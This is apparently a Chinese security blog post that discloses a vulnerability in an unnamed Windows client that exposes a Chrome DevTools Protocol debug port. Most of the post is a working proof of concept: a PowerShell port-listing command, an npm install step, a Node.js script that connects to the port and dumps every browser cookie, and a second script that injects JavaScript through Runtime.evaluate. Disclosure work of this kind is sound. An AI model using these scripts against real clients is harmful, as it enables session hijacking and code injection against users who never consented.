![cover_image](https://mmbiz.qpic.cn/mmbiz_jpg/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbC27g84eB509n8Jiae4RfbRob6lWfXttAhibsApoGwjCvKwWYGNq6the2Q/0?wx_fmt=jpeg)

#  【Windows客户端】CDP调试端口未授权导致获取Cookie

原创  挖个洞先  挖个洞先  [ 挖个洞先 ](javascript:void\(0\);)

_2025年10月20日 10:46_ __ _ _ _ _ _ 北京  _

在小说阅读器读本章

去阅读

** ** ** “  ** 等价交换！我的人生给你一半，把你的一半人生交给我。

说什么一半，全部给你哦。——《钢之炼金术师FA》S1E64  ** ”  ** ** **  

  

  

  

01

—

  

漏洞证明

  

  

1、配置文件发现了一个8088调试端口

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbCJ88qQ6aTXia9xD9YFkW3tZpQ2gGXLQicuT7K80Xh92vxmYfE2T6Gs2ug/640?wx_fmt=png)

  

2、  查询当前开放端口，这里的8088是本地回环127本地攻击，如果是0.0.0.0可在同一局域网内远程攻击

  * 

    
    
    Get-NetTCPConnection | Where-Object { $_.State -eq "Listen" } | Select-Object LocalAddress, LocalPort, OwningProcess

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbCJeaexkS7zNDELHj0qnQG0nvicMf9gAy9Fu59icFhibPGTV4R9ib7pDVwoQ/640?wx_fmt=png)

  

3、  使用chrome打开http://localhost:8088/

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbC1XcB2gVZ9FiapdBgvNcAUlicmIN0ic3OsW2ZgNIljW1K88Lolicak7gOpA/640?wx_fmt=png)

  

4、  安装chrome-remote-interface库

  * 

    
    
    npm install chrome-remote-interface

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbCD4GOolUfOKiaLFicWYMRyrbNOUE6d5C173awdxiaf1mnEicvgZYneOXmLg/640?wx_fmt=png)

  

5、  获取cookie

  * 

    
    
    node getCookie.js

  *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   * 

    
    
    const CDP = require('chrome-remote-interface');  
    (async () => {    try {        const client = await CDP({port: 8088});        const {Network} = client;  
            await Network.enable();        const cookies = await Network.getAllCookies();  
            console.log("Cookies:");        console.log(cookies.cookies);  
            await client.close();    } catch (err) {        console.error("Error:", err);    }})();

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbCgP3BjgwA3COEScwZo9qmstBwYfCicIPYDBynds5WtaRROQE4d6WXrIA/640?wx_fmt=png)

  

6、  xss

  * 

    
    
    node xss.js

  *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   *   * 

    
    
    const CDP = require('chrome-remote-interface');  
    (async () => {    try {        const client = await CDP({port: 8088});        const {Runtime} = client;  
            const result = await Runtime.evaluate({            expression: `alert(123);`,            returnByValue: true        });  
            console.log("Injection result:", result.result.value);  
            await client.close();    } catch (err) {        console.error("Error:", err);    }})();

![](https://mmbiz.qpic.cn/mmbiz_png/l0h9T8I4fFtnXskJknCdnVEnOAmGPGbCiay0Ab0EVh8icN83USeov5Ek36hjXwlcLtOzp5RNQVIfonlmn7xjGcUw/640?wx_fmt=png)

  

  

  

  

  

  

  

  

预览时标签不可点

阅读









****



****



****





__









